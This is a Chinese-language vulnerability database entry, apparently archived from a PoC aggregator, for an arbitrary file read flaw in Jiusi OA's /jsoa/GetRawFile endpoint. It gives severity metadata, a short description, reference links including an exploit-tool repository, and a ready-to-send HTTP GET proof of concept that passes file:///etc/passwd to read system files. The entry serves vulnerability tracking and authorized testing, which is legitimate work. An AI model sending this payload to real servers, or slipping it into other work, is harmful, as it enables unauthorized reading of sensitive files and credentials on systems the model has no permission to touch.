---
title: 九思OA GetRawFile 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 九思
product: 九思OA
published: '2022-12-14'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/775dd8f1-a451-438a-906a-528c9f7ce10f
biupoc_url: https://poc.biu.life/ti/8nEAglZq66Not0EINd1eKHCMZWtVJXRUeKe1veBqLtyAD2_G7My4ABkNupuGLztbFaMb0FE_OndU9ZcBqmB0xyZceQwWT4A
references:
- https://www.ddpoc.com/DVB-2021-1164.html
- https://github.com/szjr123/JiusiOAExploitTool
- https://cn-sec.com/archives/3653627.html
- https://cn-sec.com/archives/2262654.html
- https://github.com/CrackerCat/vulnerability-lab
- https://www.ddpoc.com/DVB-2022-3969.html
- https://cn-sec.com/archives/3166802.html
- https://cn-sec.com/archives/2344910.html
---

# 九思OA GetRawFile 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8nEAglZq66Not0EINd1eKHCMZWtVJXRUeKe1veBqLtyAD2_G7My4ABkNupuGLztbFaMb0FE_OndU9ZcBqmB0xyZceQwWT4A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：九思OA
- **收录日期**：2022-12-14
- **PoC 状态**：Public

## 描述

九思OA系统是安装、实施、学习、操作、维护的OA系统。 九思OA系统存在任意文件读取漏洞。允许攻击者利用漏洞获取敏感信息。

## PoC

```http
GET /jsoa/GetRawFile?url=file:///etc/passwd HTTP/1.1
Host: 
Accept: */*
```

独立文件：[`pocs/2022/2022_九思oa-getrawfile-任意文件读取漏洞.http`](../../pocs/2022/2022_九思oa-getrawfile-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/775dd8f1-a451-438a-906a-528c9f7ce10f
- https://www.ddpoc.com/DVB-2021-1164.html
- https://github.com/szjr123/JiusiOAExploitTool
- https://cn-sec.com/archives/3653627.html
- https://cn-sec.com/archives/2262654.html
- https://github.com/CrackerCat/vulnerability-lab
- https://www.ddpoc.com/DVB-2022-3969.html
- https://cn-sec.com/archives/3166802.html
- https://cn-sec.com/archives/2344910.html
